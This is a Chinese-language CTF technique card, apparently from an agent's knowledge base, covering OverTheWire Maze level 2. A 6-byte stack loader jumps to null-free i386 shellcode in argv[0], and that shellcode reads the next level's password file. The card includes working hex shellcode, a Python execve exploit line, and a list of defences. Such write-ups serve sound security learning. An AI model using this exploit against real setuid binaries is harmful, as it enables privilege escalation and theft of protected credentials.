---
schema_version: 1
technique_id: "pwn/stack-8byte-shellcode-argv-loader"
name: "8 字节栈 shellcode 限制下用 argv 指针跳到 argv[0] 长 shellcode"
category: pwn
subcategory: "shellcode/stack-exec"
status: draft
confidence: medium
prerequisites:
  - "公开授权 wargame/自建靶场；栈可执行或有可执行映射"
  - "程序复制少量字节到栈并调用；调用时栈/寄存器中保留 argv 或其他指向可控长数据的指针"
  - "可控制 argv[0]（如 Python os.execve 自定义 argv）且目标允许 NUL-free payload"
tools: ["objdump", "gdb", "python3", "sshpass"]
verified_on: "2026-12-21"
last_reviewed: ""
source_sessions:
  - "20261221-overthewire-pwn-maze2-analysis"
references:
  - "https://overthewire.org/wargames/maze/"
tags: [pwn, shellcode, stack-exec, i386, 8-byte, argv, overthewire, maze]
---

# 技巧：8 字节栈 shellcode 限制下用 argv 指针跳到 argv[0] 长 shellcode

## 1. 一句话说明

当程序只把少量字节（如 8 字节）复制到栈并 `call` 时，若调用现场栈上有指向 `argv` 的指针，可以把 loader 写成 `mov eax,[esp+4]; jmp dword [eax]`（6 字节），跳到 `argv[0]` 中放置的长 shellcode；`argv[1]` 中同时携带路径等数据供长 shellcode 使用。

## 2. 适用与失效条件

| 维度 | 内容 |
|---|---|
| 适用信号 | main 中 `strncpy(buf, argv[1], N)` 后 `call buf`；栈可执行（checksec 显示 Stack Executable/RWX） |
| 前提 | 授权公开 wargame/自建靶场；调用现场栈上有 `argv` 指针或可控指针；可通过 `os.execve` 控制 `argv[0]` 为任意非 NUL 字节串 |
| 失效/不适用 | NX 启用、stack canary 之外还有指针验证、`argv` 被清理/不可控、shellcode 需要 NUL 字节、CET/CFI |
| 常见误判 | 忘了 `argv` 字符串不能含 NUL；忘了 8 字节限制下 `strncpy` 不会补 NUL（正好覆盖 8 字节）；忘了此时 `[esp+4]` 是旧 `argv` 保存槽而不是返回地址 |

## 3. 侦察与确认

1. `objdump -d -M intel` 看 main 的参数检查、`strncpy` 长度、`call` 目标与栈帧布局；
2. checksec 确认 NX/栈执行；记录函数 prologue 后 `ebp` 偏移（如 `[ebp-0x14]=argv`，buf 在 `[ebp-0xc]`）；
3. 在 `call buf` 处计算：`call` 后 `esp = ebp-0x18`，`[esp+4] = [ebp-0x14] = argv`；
4. 验证 `os.execve(path, [bytes_argv0, bytes_argv1], env)` 是否接受 bytes 参数。

## 4. 步骤（最小可复现）

1. 构造 8 字节 loader（无 NUL）：
   `8b 44 24 04 ff 20 90 90` = `mov eax,[esp+4]; jmp dword [eax]; nop; nop`
2. `argv[1] = loader + b"/etc/maze_pass/maze3"`；前 8 字节会被 `strncpy` 复制到栈 buf 并执行，后续字节留在原串中当路径。
3. `argv[0]` 放 null-free i386 shellcode（用 `mov esi,[eax+4]; add esi,8` 取路径，再 `int 0x80` open/read/write）：
   ```python
   LOADER = bytes.fromhex("8b442404ff209090")
   SHELLCODE = bytes.fromhex(
       "8b7004""83c608""31d2""31c9""89f3""31c0""b005""cd80"
       "89c3""83ec40""89e1""31c0""b003""b240""cd80"
       "89c2""6a01""5b""31c0""b004""89e1""cd80"
       "31db""31c0""b001""cd80"
   )
   os.execve(b"/maze/maze2", [SHELLCODE, LOADER + b"/etc/maze_pass/maze3"], os.environ)
   ```
4. 运行后捕获 stdout 的密码，trim 后计算 SHA-256，并登录下一关验证。

## 5. 验证方法

- 成功：目标输出受保护文件内容（本关 11 字节含换行，trim 后 10 字节），哈希与预期一致且能登录 `maze3`（`uid=15003`）。
- 失败典型：SIGSEGV（栈布局/偏移错），`execve` 报 EINVAL（含 NUL 字节），loader 跳错地址（`[esp+4]` 不是 argv）。
- 证据强度：OverTheWire Maze level 2 公开 wargame 实测（首次即通过；自检无独立验证员）。

## 6. 变体与边界

- 变体：直接利用 `[esp+4]`/寄存器指向可控数据；将长路径/shellcode 放环境变量或 `argv[0]`；用 `call`/`pop` 自定位取 EIP（ASLR 下）；使用多阶段编码处理 NUL 限制。
- 防护：NX、CET/IBT、参数拷贝后清空环境、限制 `argv[0]`、seccomp 禁止 open/read/write；
- 合规：仅用于公开授权 wargame/自建靶场。

## 7. 证据

- `verified_on`：2026-12-21
- 来源会话：`20261221-overthewire-pwn-maze2-analysis`
- 关键数据：`secret_len=10`；`flag_sha256=ede0a022e5fa911bf91b68e131fa406d62866ce929df8c1c7236f3ef54f2e9b3`；登录 maze3 返回 `uid=15003(maze3)`。
- 本地 binary：`memory/data/raw/train/pwn/overthewire-maze-2/maze2`（gitignored）。

## 8. 相关条目与变更记录

- 相关经验：`EXP-20261221-overthewire-maze2-shellcode`
- 相关技巧：`pwn/setuid-toctou-access-open-race`、`pwn/setuid-relative-shared-lib-hijack`
- 变更：2026-12-21 初稿（lead，OverTheWire Maze2）
